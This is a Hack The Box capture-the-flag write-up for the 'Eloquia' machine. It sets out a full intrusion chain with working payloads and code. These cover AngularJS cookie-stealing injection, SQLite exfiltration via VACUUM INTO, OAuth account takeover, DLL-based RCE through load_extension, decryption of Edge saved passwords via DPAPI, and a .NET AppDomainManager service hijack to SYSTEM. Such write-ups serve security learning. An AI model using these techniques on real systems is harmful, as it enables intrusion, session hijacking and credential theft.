# Eloquia — HTB Machine (Insane)

**OS:** Windows Server 2025 (IIS 10.0) · **Difficulty:** Insane · **Rank:** #1617

**Chain:** AngularJS CSTI (XSS) -> admin cookie theft -> Django SQL Explorer -> SQLite dump (2 databases) -> OAuth account takeover -> own admin session -> DLL upload + `load_extension` RCE -> Edge DPAPI key extraction -> AES-GCM password decryption -> WinRM access -> user flag -> Failure2Ban service `.exe.config` AppDomainManager hijack -> SYSTEM -> root flag.

---

## 1. Recon

```
PORT     STATE SERVICE VERSION
80/tcp   open  http    Microsoft IIS httpd 10.0
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (WinRM)
```

`/etc/hosts`: `10.129.x.x eloquia.htb qooqle.htb`

The site is a Django blog using AngularJS 1.x client-side templates. Registration is open:

```
POST /accounts/register/  ->  username=attk1&email=a@a.htb&password1=Passw0rd123!&password2=Passw0rd123!
```

## 2. AngularJS CSTI -> admin cookie

The comment form on articles executes AngularJS expressions. The sanitizer strips `ng-*` attributes and blocks direct use of `onerror`/`window`/`document`, but `$event` is available inside an `ng-focus` handler:

```html
<p ng-focus="formData.comment=$event.view.document.cookie;submitForm()" autofocus tabindex="0">
```

Submit the comment, then use the "Report" button to notify a bot. After roughly 60-90 seconds the bot opens the page with an admin session; the `autofocus` triggers the handler, which posts the comment containing the **admin's cookie**, visible back on the page.

## 3. Django Admin -> SQL Explorer -> DB dump

The admin panel is at `/accounts/admin/`. The **SQL Explorer** plugin (`/dev/sql-explorer/`) accepts new SQLite connections.

**Connection id=2** (engine `django.db.backends.sqlite3`, name `db.sqlite3`):

```sql
VACUUM INTO 'static/assets/css/dump.css'
```

Running the query and fetching `http://eloquia.htb/static/assets/css/dump.css` returns the full Eloquia database (standard `.db`/unknown extensions return 404 on IIS, so extracting as `.css` works around that).

**Connection id=3** reaches a neighboring app's database via a relative path: name `../qooqle/db.sqlite3` -> `VACUUM INTO 'static/assets/css/qdb.css'`.

## 4. OAuth account takeover (own admin session)

From the Qooqle database: the OAuth app is **public**, with a known `client_id`, and identity is `<username>@qmail.htb`. The admin user's profile has a `qooqle_connected_account` CharField that is editable.

1. Register an account on `qooqle.htb`: `attkq / Passw0rd123!`
2. 2. In Django admin, change the admin user's `qooqle_connected_account` to `attkq@qmail.htb` (all required fields must be resubmitted: password hash as-is, email, first/last name, `is_staff`, address, image file)
   3. 3. OAuth flow: `GET eloquia.htb/accounts/oauth2/qooqle/authorize/` -> follow the `Location` header to the Qooqle authorize URL -> GET with the `attkq` cookie -> POST `allow=Authorize` -> callback `?code=` -> `GET /accounts/connect/`
      4. 4. Result: **our own admin session**, no longer dependent on the stolen cookie.
        
         5. ## 5. RCE: banner upload + `SELECT load_extension`
        
         6. The banner field on an article is a `FileField` with no validation - any file is accepted. SQL Explorer's SQLite driver has `enable_load_extension` on, so a DLL's `DllMain` executes on `LoadLibrary`:
        
         7. ```
            POST /accounts/admin/Eloquia/article/<id>/change/
              data: csrf, title, content, author=1, reported=on, _save=Save
              files: banner = (payload.dll, dll-bytes)
            ```

            ```sql
            SELECT load_extension('static/assets/images/blog/payload.dll')
            ```

            This gives RCE as the `eloquia\web` user (cwd `C:\Web\Eloquia`). Command output is written to a `.txt` file under the same uploads path and read back over HTTP. Note: the DLL is cached per process, so each execution needs a new filename.

            ## 6. DPAPI: Edge passwords -> credential access

            A DLL payload using the Windows crypto API reads `os_crypt.encrypted_key` (base64) from the Edge `Local State` file, strips the `DPAPI` prefix, and decrypts it with `CryptUnprotectData` to get the local AES key.

            The `Login Data` SQLite file (blocked by IIS's default MIME handling) is extracted the same way as above, via a separate SQL Explorer connection and `VACUUM INTO`.

            Decrypting locally - the blob format is: `v10` prefix, IV in bytes 3-15, then ciphertext+tag, AES-GCM, plaintext UTF-8:

            ```python
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM
            aes = AESGCM(KEY)
            pw = aes.decrypt(blob[3:15], blob[15:], None).decode("utf-8")
            ```

            This recovers a working set of credentials for a WinRM-enabled account.

            ## 7. WinRM -> user flag

            ```
            evil-winrm -i <target-ip> -u <recovered-user> -p '<recovered-password>'
            ```

            The session is in **Constrained Language Mode** (and WinRS execution is also restricted).

            Interesting twist: the user flag was not in the WinRM account's own profile - that profile was essentially empty, and other user folders were access-denied. The flag turned out to be on the `web` service account's desktop, and had to be read out via the earlier RCE (running as `web`), with a Win32 API-based path check to locate it.

            ## 8. Privilege escalation: AppDomainManager hijack on a Windows service

            A service installation directory under `Program Files` was writable by the compromised user. The service runs as SYSTEM and is restarted periodically by a scheduled task. Clues on the desktop (a todo file, a ProcMon log) point to its `.exe.config`:

            ```xml
            <configuration>
                <startup><supportedRuntime version="v4.0" sku=".NETFramework,Version=v4.5" /></startup>
              <appSettings>
                <add key="LogFilePath" value="C:\Web\Qooqle\log.csv" />
              </appSettings>
            </configuration>
            ```

            **Step 1** - write a small `AppDomainManager` that runs arbitrary code on domain init, compiled on-target with `csc.exe` (Constrained Language Mode blocks `Add-Type`):

            ```csharp
            using System;
            namespace EvilNS {
              public class EvilManager : AppDomainManager {
                public override void InitializeNewDomain(AppDomainSetup info) {
                  base.InitializeNewDomain(info);
                  System.Diagnostics.Process.Start("cmd.exe",
                    "/c type C:\\Users\\Administrator\\Desktop\\root.txt > C:\\Web\\Eloquia\\static\\assets\\images\\blog\\root.txt");
                }
              }
            }
            ```

            ```
            & 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe' /nologo /target:library
               /out:"...\bin\Debug\EvilManager.dll" "...\bin\Debug\EvilManager.cs"
            ```

            (Backslashes are required in the `csc` paths; forward slashes get parsed as compiler options.)

            **Step 2** - add to the service's `.exe.config`, inside the `<runtime>` section:

            ```xml
              <runtime>
                <appDomainManagerType value="EvilNS.EvilManager" />
                <appDomainManagerAssembly value="EvilManager, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
              </runtime>
            ```

            **Step 3** - wait for the scheduled restart (a few minutes). When the service starts back up as SYSTEM, `InitializeNewDomain` runs and the root flag is copied out to a web-readable path.

            ---

            ## Lessons / notes

            - Escaping an AngularJS sandbox: `$event` is only available inside a DOM event handler such as `ng-focus`; `autofocus tabindex="0"` triggers it without further interaction.
            - - Django SQL Explorer's `load_extension` is an easy RCE primitive; `VACUUM INTO` is a universal way to exfiltrate any readable SQLite file, even a locked one like the browser's login database.
              - - IIS returns 404 for `.db` and other unrecognized extensions - rename exfiltrated files to a known extension like `.css`.
                - - A public OAuth client plus an editable "connected account" field on a user profile is a full account-takeover primitive.
                  - - A loaded DLL stays cached in the process - use a new filename for each execution.
                    - - Chromium passwords are stored as UTF-8, not UTF-16.
                      - - `.exe.config` + `appDomainManager*` is a strong SYSTEM-level primitive on older .NET Framework services; compiling on-target with `csc.exe` bypasses Constrained Language Mode's block on `Add-Type`.
                        - - The user flag was not on the compromised account's own desktop - when stuck, check every user's desktop reachable from your current RCE context.
                          - 
